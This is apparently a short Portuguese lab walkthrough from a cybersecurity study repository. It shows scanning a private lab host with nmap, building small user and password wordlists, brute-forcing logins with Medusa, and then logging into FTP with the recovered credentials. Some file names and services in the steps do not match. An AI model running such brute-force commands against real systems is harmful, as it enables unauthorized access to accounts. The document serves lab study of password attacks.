#Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

# Estudos de Cibersegurança

# Verificar conectividade
ping -c 4 192.168.56.101

# Identificar portas e serviços
nmap -sV 192.168.56.101



nmap -sV -p 21,22,23,80,139,445,2121 192.168.56.101

ftp 192.168.56.101

Connected to 192.168.56.101.

# Tentando fazer o login sem saber o nome de usuário e senha.

220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): admin
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed

ftp> quit
221 Goodbye.

# Criar lista de usuários
printf "user\nmsfadmin\nadmin\nroot\n" > wordlists/users.txt

# Criar lista de senhas
printf "123456\npassword\nqwerty\nmsfadmin\n" > wordlists/pass.txt

# Fazendo um ataque de força bruta com medusa
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

# Após o ataque de força bruta ter sucesso use o nome e senha de usuário e faça o seguinte teste
ftp 192.168.56.101                                                               
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> 

# E assim temos um de muitos tipos de Black Hat Hacking.

##Licença 
comercialmente

###Olhar se inspirar